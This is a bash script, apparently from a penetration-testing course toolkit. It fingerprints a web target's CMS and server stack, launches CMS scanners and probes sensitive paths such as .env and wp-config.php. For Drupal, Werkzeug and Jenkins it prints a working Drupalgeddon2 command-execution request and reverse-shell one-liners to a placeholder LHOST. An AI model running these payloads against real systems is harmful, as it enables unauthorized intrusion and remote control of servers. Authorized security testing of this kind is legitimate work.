#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - CMS & Web Technology Detector
#
# Usage:
#   ./cms_detect.sh <TARGET_URL> [OUTPUT_DIR]
#
# Example:
#   ./cms_detect.sh http://10.10.10.10 ./output/10.10.10.10/03_web
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_URL="${1:-}"
OUT="${2:-/tmp/cms_$(date +%s)}"

if [[ -z "$TARGET_URL" ]]; then
    echo "Usage: $0 <TARGET_URL> [OUTPUT_DIR]"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }

echo -e "${CYAN}"
echo "============================================================"
echo "         CMS & WEB TECHNOLOGY DETECTOR"
echo "============================================================"
echo -e "${NC}"
echo "Target  : $TARGET_URL"
echo "Output  : $OUT"
echo

DETECTED_CMS="unknown"
DETECTED_TOOLS=()

# ─────────────────────────────────────────────
# Fetch page content and headers
# ─────────────────────────────────────────────
info "Fetching headers and page content..."

HEADERS=$(curl -sIL --max-time 10 "$TARGET_URL" 2>/dev/null)
BODY=$(curl -skL --max-time 15 "$TARGET_URL" 2>/dev/null)
COMBINED="${HEADERS}
${BODY}"

echo "$HEADERS" > "$OUT/cms_headers.txt"
echo "$BODY" > "$OUT/cms_body.txt"

# ─────────────────────────────────────────────
# CMS Detection
# ─────────────────────────────────────────────
info "Detecting CMS..."

detect() {
    local name="$1"; local pattern="$2"
    if echo "$COMBINED" | grep -qiE "$pattern"; then
        hit "CMS Detected: $name"
        DETECTED_CMS="$name"
        DETECTED_TOOLS+=("$name")
        return 0
    fi
    return 1
}

detect "WordPress"    "wp-content|wp-includes|wordpress|wp-json"
detect "Joomla"       "joomla|\/components\/com_|index\.php\?option=com_"
detect "Drupal"       "drupal|sites\/all\/|misc\/drupal\.js"
detect "Mezzanine"    "mezzanine|cartridge|django-mezzanine"
detect "Django"       "csrfmiddlewaretoken|django|__admin|staticfiles"
detect "Laravel"      "laravel_session|XSRF-TOKEN|laravel"
detect "Symfony"      "symfony|app\.php|app_dev\.php"
detect "Ruby on Rails" "X-Runtime.*ms|_rails_session"
detect "ASP.NET"      "ASP\.NET|__VIEWSTATE|__EVENTVALIDATION|\.aspx"
detect "DotNetNuke"   "DotNetNuke|dnncore|DesktopModules"
detect "Magento"      "magento|Mage\.Cookies|\/skin\/frontend\/"
detect "Shopify"      "shopify|cdn\.shopify|Shopify\.theme"
detect "Ghost"        "ghost-sdk|content\.ghost\.io"
detect "Struts"       "struts|\.action\?|\.do\?"
detect "WebLogic"     "WebLogic|Oracle WebLogic"
detect "Tomcat"       "Apache Tomcat|Coyote|tomcat"
detect "Jenkins"      "Jenkins|hudson|X-Hudson"
detect "Grafana"      "Grafana|grafana_session"
detect "Kibana"       "kibana|Elastic"
detect "GitLab"       "GitLab|gl-user-avatar"
detect "phpMyAdmin"   "phpMyAdmin|pma_|PMA_"
detect "Roundcube"    "roundcube|rcube"
detect "SaltStack"    "SaltStack|salt-api"
detect "Werkzeug"     "Werkzeug|werkzeug.debug"

# ─────────────────────────────────────────────
# Tech Stack Detection
# ─────────────────────────────────────────────
info "Detecting tech stack..."

check_header() {
    local label="$1"; local pattern="$2"
    if echo "$HEADERS" | grep -qiE "$pattern"; then
        ok "Server Tech: $label"
    fi
}

check_header "nginx"          "Server: nginx"
check_header "Apache"         "Server: Apache"
check_header "IIS"            "Server: Microsoft-IIS"
check_header "PHP"            "X-Powered-By: PHP"
check_header "ASP.NET"        "X-Powered-By: ASP.NET"
check_header "OpenSSL"        "OpenSSL"
check_header "CloudFlare"     "cf-ray|cloudflare"
check_header "AWS"            "x-amz|amazonaws"

# ─────────────────────────────────────────────
# Auto-launch scanner based on detected CMS
# ─────────────────────────────────────────────
echo
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
MODULES_DIR="$(dirname "$SCRIPT_DIR")"

case "${DETECTED_CMS,,}" in
    "wordpress")
        hit "WordPress Detected! Launching WPScan..."
        if command -v wpscan >/dev/null 2>&1; then
            wpscan --url "$TARGET_URL" \
                   --enumerate u,vp,vt,tt \
                   --no-banner \
                   --output "$OUT/wpscan_output.txt" 2>/dev/null
            ok "WPScan output: $OUT/wpscan_output.txt"
        else
            warn "wpscan not installed. Install: gem install wpscan"
        fi
        echo
        info "WordPress attack script:"
        echo "  $MODULES_DIR/web/wordpress_attack.sh $TARGET_URL $OUT/wp"
        echo
        info "Common WordPress exploit paths:"
        echo "  ${TARGET_URL}/wp-admin/admin-ajax.php"
        echo "  ${TARGET_URL}/xmlrpc.php (brute force & XXE)"
        echo "  ${TARGET_URL}/wp-content/uploads/ (file uploads)"
        echo "  ${TARGET_URL}/?author=1 (user enumeration)"
        ;;

    "joomla")
        hit "Joomla Detected! Scanning..."
        if command -v joomscan >/dev/null 2>&1; then
            joomscan --url "$TARGET_URL" > "$OUT/joomscan.txt" 2>/dev/null
            ok "JoomScan output: $OUT/joomscan.txt"
        fi
        info "Common Joomla paths:"
        echo "  ${TARGET_URL}/administrator/ (admin panel)"
        echo "  ${TARGET_URL}/configuration.php (config backup)"
        ;;

    "drupal")
        hit "Drupal Detected! Scanning..."
        if command -v droopescan >/dev/null 2>&1; then
            droopescan scan drupal -u "$TARGET_URL" > "$OUT/droopescan.txt" 2>/dev/null
        fi
        info "Critical Drupal CVEs:"
        echo "  CVE-2018-7600 (Drupalgeddon2): curl '${TARGET_URL}/?q=user/password&name[%23post_render][]=passthru&name[%23type]=markup&name[%23markup]=id' --data 'form_id=user_pass&_triggering_element_name=name&_triggering_element_value=admin'"
        echo "  CVE-2019-6340 (REST RCE): searchsploit drupal 8.5"
        ;;

    "werkzeug")
        hit "Werkzeug Debug Console Detected! Attempting access..."
        info "Try accessing the interactive debug console:"
        echo "  curl -s ${TARGET_URL}/console"
        echo "  # If open, execute Python:"
        echo "  import subprocess; subprocess.Popen(['bash','-c','bash -i >& /dev/tcp/LHOST/4444 0>&1'])"
        ;;

    "jenkins")
        hit "Jenkins Detected!"
        info "Jenkins exploit paths:"
        echo "  ${TARGET_URL}/script (Groovy Script Console - RCE)"
        echo "  Thread.start { 'bash -c {bash,-i,>&,/dev/tcp/LHOST/4444,0>&1}'.execute() }"
        echo "  ${TARGET_URL}/api/json (list jobs)"
        echo "  searchsploit jenkins"
        ;;

    *)
        info "CMS: $DETECTED_CMS - running general web enumeration."
        if [[ -f "$MODULES_DIR/web.sh" ]]; then
            # web.sh expects a bare host/IP (it builds its own
            # "http://${TARGET}:${PORT}" URLs internally) - TARGET_URL
            # here is already a full URL, so passing it as-is produces
            # a malformed "http://http://host:80:80" that every curl
            # call inside web.sh silently fails against. Strip the
            # scheme, port, and any path first.
            BARE_HOST="$(echo "$TARGET_URL" | sed -E 's#^[a-zA-Z]+://##; s#[:/].*$##')"
            "$MODULES_DIR/web.sh" "$BARE_HOST" "$OUT"
        fi
        ;;
esac

# ─────────────────────────────────────────────
# Probe sensitive paths regardless of CMS
# ─────────────────────────────────────────────
echo
info "Probing common sensitive paths..."

SENSITIVE_PATHS=(
    "/.git/HEAD"
    "/.env"
    "/config.php"
    "/wp-config.php"
    "/web.config"
    "/.htaccess"
    "/backup.zip"
    "/backup.tar.gz"
    "/db.sql"
    "/admin"
    "/administrator"
    "/phpmyadmin"
    "/console"
    "/actuator"
    "/actuator/env"
    "/api/v1/"
    "/swagger-ui.html"
    "/api-docs"
    "/robots.txt"
    "/.well-known/security.txt"
)

{
    echo "=== SENSITIVE PATH PROBE - $(date) ==="
    echo "Target: $TARGET_URL"
    echo
} > "$OUT/cms_sensitive_paths.txt"

for PATH_PROBE in "${SENSITIVE_PATHS[@]}"; do
    RESP_CODE=$(curl -sk --max-time 5 -o /dev/null -w "%{http_code}" "${TARGET_URL}${PATH_PROBE}" 2>/dev/null)
    if [[ "$RESP_CODE" == "200" || "$RESP_CODE" == "403" ]]; then
        hit "HTTP $RESP_CODE : ${TARGET_URL}${PATH_PROBE}"
        echo "[$RESP_CODE] ${TARGET_URL}${PATH_PROBE}" >> "$OUT/cms_sensitive_paths.txt"
    fi
done

echo
ok "CMS detection complete. Results: $OUT"
